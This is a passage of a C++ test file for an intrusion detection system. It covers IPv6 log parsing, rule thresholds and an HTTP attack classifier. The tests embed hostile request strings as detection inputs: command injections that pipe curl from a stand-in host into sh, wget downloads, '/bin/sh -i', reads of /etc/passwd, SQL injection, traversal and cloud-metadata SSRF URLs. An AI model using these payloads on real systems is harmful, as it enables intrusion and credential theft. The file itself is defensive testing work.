    EXPECT_EQ(addrpfx::format_addr(a, true), "2001:db8::/64");
}

TEST(KernelRules, SynAndUdpSurgesHaveSeparateCooldowns) {
    RuleEngine rules("config/rules.yaml");
    auto surge = [](const char* kind, int64_t t) {
        Event e;
        e.type = "traffic_surge"; e.src_ip = "198.19.209.7"; e.target = kind; e.event_time_ms = t; e.severity = 4;
        return e;
    };
    EXPECT_EQ(rules.process(surge("UDP", T)).size(), 1u);
    EXPECT_EQ(rules.process(surge("UDP", T + 30000)).size(), 0u);   // same kind, within the cooldown
    EXPECT_EQ(rules.process(surge("SYN", T + 60000)).size(), 1u);   // the other kind isn't muted
}

// ---------------- IPv6 through the user-space pipeline ----------------
TEST(Ipv6Pipeline, SshNginxAndDnsLinesGiveCanonicalSources) {
    LogParser ssh("config/parsers/s01-parse/ssh-auth.yaml");
    ParsedLine pl;
    ASSERT_TRUE(ssh.parse_line("2026-12-10T17:00:00+0000 host sshd[42]: Failed password for root from "
                               "2001:DB8:0:0::7 port 50122 ssh2",
                               pl));
    EXPECT_EQ(event_from_typed_line(pl, "ssh_log", 0).src_ip, "2001:db8::7");
    // An IPv4 client on a dual-stack socket is logged as ::ffff:a.b.c.d;
    // it must count as the same source as plain a.b.c.d.
    ASSERT_TRUE(ssh.parse_line("2026-12-10T17:00:00+0000 host sshd[42]: Invalid user bob from ::ffff:198.51.100.4 "
                               "port 50122",
                               pl));
    EXPECT_EQ(event_from_typed_line(pl, "ssh_log", 0).src_ip, "198.51.100.4");

    LogParser web("config/parsers/s01-parse/nginx-access.yaml");
    ASSERT_TRUE(web.parse_line("2001:db8:0:1::20 - - [10/Dec/2026:17:09:34 +0000] \"GET /../../etc/passwd HTTP/1.1\" "
                               "404 0 \"-\" \"curl/8.0\"",
                               pl));
    auto events = http_events_from_line(pl, classifier(), "http_log", 0);
    ASSERT_FALSE(events.empty());
    for (const auto& e : events) EXPECT_EQ(e.src_ip, "2001:db8:0:1::20");

    LogParser dns("config/parsers/s01-parse/dns-query.yaml");
    ASSERT_TRUE(dns.parse_line("2026-12-10T23:14:58+0530 query[16] a.example.net from 2001:db8::53#51347", pl));
    EXPECT_EQ(dns_event_from_line(pl, "dns_log", 0).src_ip, "2001:db8::53");
}

TEST(Ipv6Pipeline, RulesFireForIpv6SourcesAndKernelPrefixes) {
    auto re = engine_with(
        "- {name: B, type: threshold, match_type: ssh_failed, threshold: 3, window_seconds: 60,"
        " severity: high, action: block, block_seconds: 60}\n");
    std::size_t alerts = 0;
    for (int i = 0; i < 3; i++) alerts += re->process(ev("ssh_failed", "2001:db8::9", T + i * 1000)).size();
    EXPECT_EQ(alerts, 1u);
    // Kernel IPv6 events name the source /64.
    alerts = 0;
    for (int i = 0; i < 3; i++) alerts += re->process(ev("ssh_failed", "2001:db8:1:2::/64", T + i * 1000)).size();
    EXPECT_EQ(alerts, 1u);
    EXPECT_TRUE(re->process(ev("ssh_failed", "not-an-address", T)).empty());
}

// ---------------- scoring: blocks for attacks, not for text ----------------

// Requests real sites see every day. None may block on its own.
TEST(WebScoring, EverydayLookalikesDontBlock) {
    for (const char* t : {
             "/search?q=select+*+from+users+where+id+%3D+1",
             "/search?q=javascript%3A+the+good+parts",
             "/search?q=C%3A%5CProgram+Files%5C",
             "/search?q=what+is+169.254.169.254",
             "/search?q=how+to+%3Bcat+a+file",
             "/blog?comment=use+%60ls+-la%60+to+list",
         }) {
        EXPECT_LT(top_score(t), 10) << t;
    }
    // Paths that are ordinary values: not even a hint.
    for (const char* t : {"/login?next=/dev/dashboard", "/docs?path=/usr/share/doc", "/up?path=/var/www/uploads/a.png",
                          "/r?next=/lib/books/42", "/m?view=metadata", "/o?id=2852039166", "/p?gw=169.254.1.1",
                          "/t?tags=rock+%26+roll", "/t?co=AT%26T", "/t?x=salt%3B+pepper", "/t?x=fish+%26+chips%3B+cat+videos"}) {
        EXPECT_EQ(top_score(t), 0) << t << " -> " << (types(t).empty() ? "" : *types(t).begin());
    }
}

TEST(WebScoring, ClearAttacksBlockOnTheirOwn) {
    for (const char* t : {
             "/item?id=1%27+OR+%271%27%3D%271",
             "/p?next=javascript:alert(1)",
             "/f?file=../../../etc/passwd",
             "/f?file=php://filter/convert.base64-encode/resource=index.php",
             "/fetch?url=http://instance-data/latest/meta-data/",
         }) {
        EXPECT_EQ(top_score(t), 10) << t;
    }
}

TEST(WebScoring, WeakSignsNeedCompany) {
    EXPECT_EQ(top_score("/f?file=../config.php"), 5);
    EXPECT_EQ(top_score("/f?file=/etc/nginx/"), 5);
    EXPECT_EQ(top_score("/f?file=C:/temp/x"), 5);
    // two weak signs in one request
    EXPECT_EQ(top_score("/f?a=../config.php&b=/etc/x"), 5) << "one type only counts once";
}

TEST(WebDetect, CommandInjection) {
    for (const char* t : {"/ping?host=1.1.1.1%3Bcat+/etc/passwd", "/ping?host=x%7Cid", "/ping?host=%24(whoami)",
                          "/ping?host=%60id%60", "/ping?host=x%0aid", "/ping?host=x%26%26curl+http://e.example/s%7Csh",
                          "/ping?host=x%3B%24%7BIFS%7Dcat%24%7BIFS%7D/etc/passwd", "/ping?host=x%3Bwget+http://e.example/a",
                          "/ping?host=x%3B/bin/sh+-i", "/ping?host=x%7C%7Cping+-c+3+127.0.0.1"}) {
        EXPECT_TRUE(has(types(t), "http_cmdi")) << t;
        EXPECT_EQ(top_score(t), 10) << t;
    }
    EXPECT_EQ(HttpClassifier::command_injection("x;cat /etc/passwd"), ";cat");
    EXPECT_EQ(HttpClassifier::command_injection("$(whoami)"), "$(whoami");
    for (const char* v : {"rock & roll", "AT&T", "salt; pepper", "Tom & Jerry; cats", "50% off; buy now", "a|b|c",
                          "R&D; echo chamber", "C# | F#", "a;sleep well"}) {
        EXPECT_EQ(HttpClassifier::command_injection(v), "") << v;
    }
}

TEST(WebDetect, MetadataInEveryURLSpelling) {
    for (const char* v : {"http://instance-data/latest/", "http://[::ffff:a9fe:a9fe]/", "http://[::ffff:169.254.169.254]/",
                          "http://169.254.43518/", "http://0xa9.254.169.254/", "http://0xa9.0xfe.0xa9.0xfe/",
                          "https://169.254.169.254./", "169.254.169.254/latest/meta-data", "//169.254.169.254/",
                          "http://a:b@169.254.169.254:80/", "http://metadata/computeMetadata/v1/",
                          "http://100.100.100.200/latest/", "http://169.254.170.2/v2/credentials",
                          "https://ok.example/?next=http://2852039166/"}) {
        EXPECT_NE(HttpClassifier::metadata_address(v), "") << v;
    }
    for (const char* v : {"what is 169.254.169.254", "metadata", "2852039166", "169.254.1.1", "http://169.254.1.1/",
                          "http://example.com/169.254.169.254", "http://[2001:db8::1]/"}) {
        EXPECT_EQ(HttpClassifier::metadata_address(v), "") << v;
    }
}

TEST(WebDetect, TraversalForms) {
    for (const char* t : {"/app/..;/manager/html", "/f?page=..;/..;/..;/etc/passwd",
                          "/f?page=php://input", "/f?page=phar://x.phar/a", "/f?page=../config.php"}) {
        EXPECT_TRUE(has(types(t), "http_traversal")) << t;
    }
    EXPECT_EQ(top_score("/app/..;/manager/html"), 10);
}

// The shipped rules, through the same path as live log lines.
namespace {
struct LiveRules {
    RuleEngine engine{"config/rules.yaml"};
    HttpClassifier cls{engine};
    LogParser parser{"config/parsers/s01-parse/nginx-access.yaml"};
    int64_t t = 1796000000000;
    int64_t step_ms = 100;
    std::vector<std::string> fired;
    void get(const std::string& ip, const std::string& target, int status = 200,
             const std::string& ua = "Mozilla/5.0 (X11; Linux x86_64)") {
        ParsedLine pl;
        std::string line = ip + " - - [10/Dec/2026:17:09:34 +0000] \"GET " + target + " HTTP/1.1\" " +
                           std::to_string(status) + " 100 \"-\" \"" + ua + "\"";
        ASSERT_TRUE(parser.parse_line(line, pl)) << line;
        pl.event_time_ms = (t += step_ms);
        for (const auto& e : http_events_from_line(pl, cls, "nginx", t)) {
            for (const auto& a : engine.process(e)) fired.push_back(a.rule);
        }
    }
    bool has(const std::string& rule) const { return std::count(fired.begin(), fired.end(), rule) > 0; }
};
}  // namespace

TEST(WebRules, SearchBoxSqlDoesntBlockButSqlmapDoes) {
    LiveRules r;
    r.get("198.51.100.20", "/search?q=select+*+from+users+where+id+%3D+1");
    EXPECT_FALSE(r.has("HTTP_SQLI"));
    for (int i = 0; i < 4; i++) r.get("198.51.100.21", "/search?q=1%27+OR+1%3D1--+" + std::to_string(i));
    EXPECT_TRUE(r.has("HTTP_SQLI")) << "repeated injection attempts through the search box";
    LiveRules r2;
    r2.get("198.51.100.22", "/item?id=1%27+OR+%271%27%3D%271");
    EXPECT_TRUE(r2.has("HTTP_SQLI"));
}

TEST(WebRules, NewScannersAfterTenRequests) {
    for (const char* ua : {"Fuzz Faster U Fool v2.1.0-dev", "Mozilla/5.0 (compatible; Nuclei - Open-source project)",
                           "feroxbuster/2.10.4", "Wfuzz/3.1.0", "Mozilla/4.0 (Hydra)"}) {
        LiveRules r;
        r.get("198.51.100.30", "/", 200, ua);
        EXPECT_FALSE(r.has("HTTP_SCANNER")) << ua << ": one request isn't a scan";
        for (int i = 0; i < 9; i++) r.get("198.51.100.30", "/x" + std::to_string(i), 404, ua);
        EXPECT_TRUE(r.has("HTTP_SCANNER")) << ua;
    }
}

TEST(WebRules, ReconIsMissingPagesNotMissingImages) {
    LiveRules r;
    // a page whose theme is missing 22 images, viewed by one visitor
    r.get("198.51.100.40", "/shop");
    for (int i = 0; i < 22; i++) r.get("198.51.100.40", "/theme/img" + std::to_string(i) + ".png", 404);
    EXPECT_FALSE(r.has("HTTP_RECON"));
    // 15 probes in a minute
    for (const char* p : {"/.env", "/.git/config", "/wp-login.php", "/admin", "/phpmyadmin/", "/backup.zip", "/config.php",
                          "/server-status", "/.aws/credentials", "/debug", "/console", "/actuator/env", "/xmlrpc.php",
                          "/old/", "/test.php"}) {
        r.get("198.51.100.41", p, 404);
    }
    EXPECT_TRUE(r.has("HTTP_RECON"));
    // a busy client (an office NAT) with a few broken links among 100 pages
    LiveRules busy;
    for (int i = 0; i < 100; i++) {
        busy.get("198.51.100.42", "/page" + std::to_string(i));
        if (i % 9 == 0) busy.get("198.51.100.42", "/gone" + std::to_string(i), 404);
    }
    EXPECT_FALSE(busy.has("HTTP_RECON"));
}

TEST(WebRules, FloodIgnoresStaticAssets) {
    LiveRules r;
    r.step_ms = 20;
    for (int i = 0; i < 320; i++) r.get("198.51.100.50", "/assets/a" + std::to_string(i % 40) + ".js");
    EXPECT_FALSE(r.has("HTTP_FLOOD"));
    for (int i = 0; i < 320; i++) r.get("198.51.100.51", "/api/x");
    EXPECT_TRUE(r.has("HTTP_FLOOD"));
    EXPECT_TRUE(is_static_asset_path("/a/b.WOFF2"));
    EXPECT_FALSE(is_static_asset_path("/a.js/run"));
    EXPECT_FALSE(is_static_asset_path("/api/items"));
}

TEST(WebRules, CommandInjectionThroughTheLog) {
    LiveRules r;
    r.get("198.51.100.60", "/ping?host=127.0.0.1%3Bcat+/etc/passwd");
    EXPECT_TRUE(r.has("HTTP_CMD_INJECTION"));
}

TEST(WebRules, NewOptionsAreChecked) {
    auto load = [](const std::string& yaml) {
        std::string path = tmp_path("web_opts_") + std::to_string(getpid()) + ".yaml";
        std::ofstream(path) << yaml;
        try {
            RuleEngine e(path);
            return std::string();
        } catch (const std::exception& ex) {
            return std::string(ex.what());
        }
    };
    const std::string base = "- {name: R, type: threshold, match_type: http_request, threshold: 5, window_seconds: 60, severity: low, ";
    EXPECT_NE(load(base + "action: alert, ratio_of: http_request}").find("go together"), std::string::npos);
    EXPECT_NE(load(base + "action: alert, ratio_of: http_request, min_ratio: 2}").find("min_ratio"), std::string::npos);
    EXPECT_NE(load(base + "action: alert, simulate: true}").find("simulate"), std::string::npos);
    EXPECT_EQ(load(base + "action: block, block_seconds: 60, simulate: true, skip_static: true}"), "");
}
